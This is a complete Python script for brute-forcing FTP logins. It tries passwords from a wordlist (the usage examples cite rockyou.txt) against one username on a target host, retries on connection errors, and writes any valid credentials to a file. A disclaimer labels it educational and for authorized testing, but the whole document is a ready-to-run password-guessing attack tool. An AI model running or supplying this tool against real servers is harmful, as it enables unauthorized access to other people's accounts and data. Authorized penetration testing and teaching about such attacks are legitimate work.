#!/usr/bin/env python3
"""
FTP Brute Force Tool - Basic Version
=====================================

A basic FTP brute-forcing script that accepts a single username and a password list.
This script tests passwords sequentially without multi-threading and implements a retry
mechanism for FTP errors.

DISCLAIMER: This tool is for educational and ethical hacking purposes only.
Unauthorized access to systems without permission is illegal.

Author: Educational Project
Date: 2025
"""

import ftplib
import argparse
import time
import sys
from typing import Optional


def save_successful_login(hostname: str, username: str, password: str) -> None:
    """
    Save successful login credentials to a file.
    
    Args:
        hostname: The FTP server hostname
        username: The successful username
        password: The successful password
    """
    with open("successful_logins.txt", "a") as f:
        f.write(f"[+] Success: {hostname} | Username: {username} | Password: {password}\n")
    print(f"\n[+] Credentials saved to successful_logins.txt")


def attempt_login(hostname: str, port: int, username: str, password: str, timeout: int = 10) -> bool:
    """
    Attempt to login to FTP server with given credentials.
    
    Args:
        hostname: FTP server hostname or IP
        port: FTP server port
        username: Username to try
        password: Password to try
        timeout: Connection timeout in seconds
    
    Returns:
        bool: True if login successful, False otherwise
    """
    try:
        ftp = ftplib.FTP(timeout=timeout)
        ftp.connect(hostname, port)
        ftp.login(username, password)

        
        # If we get here, login was successful
        print(f"\n[+] SUCCESS! Valid credentials found:")
        print(f"    Host: {hostname}")
        print(f"    Username: {username}")
        print(f"    Password: {password}")
        
        # Try to list directory to confirm access
        try:
            files = ftp.nlst()
            print(f"    Accessible files: {len(files)} items")
        except Exception:
            print(f"    Directory listing not available")
        
        ftp.quit()
        return True
        
    except ftplib.error_perm as e:
        # Permanent error (authentication failed)
        print(f"[-] Failed: {username}:{password} - {str(e)}")
        return False
        
    except ftplib.error_temp as e:
        # Temporary error (rate limit, etc.)
        print(f"[!] Temporary error: {str(e)}")
        raise  # Re-raise to trigger retry
        
    except Exception as e:
        print(f"[!] Error: {str(e)}")
        raise  # Re-raise to trigger retry


def brute_force_ftp(hostname: str, port: int, username: str, password_file: str, 
                    max_retries: int = 3, retry_delay: int = 5, timeout: int = 10) -> None:
    """
    Perform brute force attack on FTP server.
    
    Args:
        hostname: FTP server hostname or IP
        port: FTP server port
        username: Username to attack
        password_file: Path to file containing passwords
        max_retries: Maximum retry attempts for failed connections
        retry_delay: Delay between retries in seconds
        timeout: Connection timeout in seconds
    """
    print(f"\n{'='*60}")
    print(f"FTP Brute Force Attack - Basic Version")
    print(f"{'='*60}")
    print(f"Target: {hostname}:{port}")
    print(f"Username: {username}")
    print(f"Password file: {password_file}")
    print(f"Max retries: {max_retries}")
    print(f"{'='*60}\n")

    
    # Read password list
    try:
        with open(password_file, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] Error: Password file '{password_file}' not found!")
        sys.exit(1)
    except Exception as e:
        print(f"[!] Error reading password file: {str(e)}")
        sys.exit(1)
    
    print(f"[+] Loaded {len(passwords)} passwords from file")
    print(f"[+] Starting brute force attack...\n")
    
    # Track progress
    tested = 0
    successful = False
    
    # Test each password
    for password in passwords:
        tested += 1
        print(f"[{tested}/{len(passwords)}] Testing: {password}", end=" ")
        
        # Retry mechanism
        for attempt in range(max_retries):
            try:
                if attempt_login(hostname, port, username, password, timeout):
                    save_successful_login(hostname, username, password)
                    successful = True
                    break
                break  # No exception means we got a response (failed auth)
                
            except Exception as e:
                if attempt < max_retries - 1:
                    print(f"\n[!] Connection error (attempt {attempt + 1}/{max_retries}): {str(e)}")
                    print(f"[!] Retrying in {retry_delay} seconds...")
                    time.sleep(retry_delay)
                else:
                    print(f"\n[!] Max retries reached for this password. Skipping...")
        
        if successful:
            break
    
    # Final summary
    print(f"\n{'='*60}")
    print(f"Attack Summary")
    print(f"{'='*60}")
    print(f"Total passwords tested: {tested}/{len(passwords)}")
    print(f"Successful login: {'Yes' if successful else 'No'}")
    print(f"{'='*60}\n")
    
    if not successful:
        print("[-] No valid credentials found.")
        sys.exit(0)



def main():
    """Main function to parse arguments and start the attack."""
    parser = argparse.ArgumentParser(
        description="Basic FTP Brute Force Tool - For Educational Purposes Only",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python ftp_brute.py -t 192.168.1.100 -u admin -p passwords.txt
  python ftp_brute.py -t ftp.example.com -u root -p /usr/share/wordlists/rockyou.txt -r 5 -d 3
  
Disclaimer:
  This tool is for educational and authorized testing only.
  Unauthorized access to computer systems is illegal.
        """
    )
    
    parser.add_argument(
        "-t", "--target",
        required=True,
        help="Target FTP server hostname or IP address"
    )
    
    parser.add_argument(
        "--port",
        type=int,
        default=21,
        help="FTP server port (default: 21)"
    )
    
    parser.add_argument(
        "-u", "--username",
        required=True,
        help="Username to brute force"
    )
    
    parser.add_argument(
        "-p", "--passwords",
        required=True,
        help="Path to password list file"
    )
    
    parser.add_argument(
        "-r", "--retries",
        type=int,
        default=3,
        help="Maximum retry attempts for failed connections (default: 3)"
    )
    
    parser.add_argument(
        "-d", "--delay",
        type=int,
        default=5,
        help="Delay between retries in seconds (default: 5)"
    )
    
    parser.add_argument(
        "--timeout",
        type=int,
        default=10,
        help="FTP connection timeout in seconds (default: 10)"
    )
    
    args = parser.parse_args()
    
    # Validate inputs
    if args.retries < 1:
        print("[!] Error: Retries must be at least 1")
        sys.exit(1)
    
    if args.delay < 0:
        print("[!] Error: Delay cannot be negative")
        sys.exit(1)
    
    if args.port < 1 or args.port > 65535:
        print("[!] Error: Port must be between 1 and 65535")
        sys.exit(1)
    
    # Start the brute force attack
    try:
        brute_force_ftp(
            hostname=args.target,
            port=args.port,
            username=args.username,
            password_file=args.passwords,
            max_retries=args.retries,
            retry_delay=args.delay,
            timeout=args.timeout
        )
    except KeyboardInterrupt:
        print("\n\n[!] Attack interrupted by user. Exiting...")
        sys.exit(0)



if __name__ == "__main__":
    main()
